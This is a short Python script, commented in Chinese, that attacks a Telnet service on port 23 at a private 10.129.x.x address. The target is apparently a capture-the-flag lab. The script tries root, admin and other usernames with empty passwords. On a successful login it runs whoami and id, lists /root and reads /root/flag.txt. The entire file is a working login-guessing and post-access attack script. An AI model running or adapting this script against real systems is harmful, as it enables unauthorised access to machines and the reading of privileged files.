#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
攻击端口23 - Telnet空密码
"""

import socket
import time

host = "10.129.98.72"
port = 23

print("=" * 60)
print("Attacking Port 23 (Telnet)")
print("=" * 60)
print(f"Target: {host}:{port}")
print()

# 尝试的用户名
usernames = ["root", "admin", "user", "guest", "meow", "administrator"]

for username in usernames:
    print(f"\n[*] Trying: {username}:(empty password)")
    
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(10)
        s.connect((host, port))
        
        # 读取欢迎信息
        time.sleep(0.5)
        welcome = s.recv(4096).decode('utf-8', errors='ignore')
        print(f"Welcome: {welcome[:100]}...")
        
        # 发送用户名
        s.send((username + "\n").encode())
        time.sleep(0.5)
        
        # 读取密码提示
        prompt = s.recv(4096).decode('utf-8', errors='ignore')
        print(f"Prompt: {prompt[:50]}...")
        
        # 发送空密码
        s.send(b"\n")
        time.sleep(2)
        
        # 读取响应
        response = s.recv(4096).decode('utf-8', errors='ignore')
        
        if "incorrect" not in response.lower() and "failed" not in response.lower():
            print(f"\n[+] SUCCESS! {username}:(empty)")
            print()
            print("Response:")
            print(response)
            print()
            
            # 执行命令
            commands = ["whoami", "id", "ls -la /root", "cat /root/flag.txt"]
            
            for cmd in commands:
                print(f"$ {cmd}")
                s.send((cmd + "\n").encode())
                time.sleep(1)
                output = s.recv(8192).decode('utf-8', errors='ignore')
                print(output)
                print()
            
            s.close()
            break
        else:
            print(f"[-] Failed")
            s.close()
            
    except Exception as e:
        print(f"[-] Error: {e}")

print("\nDone!")
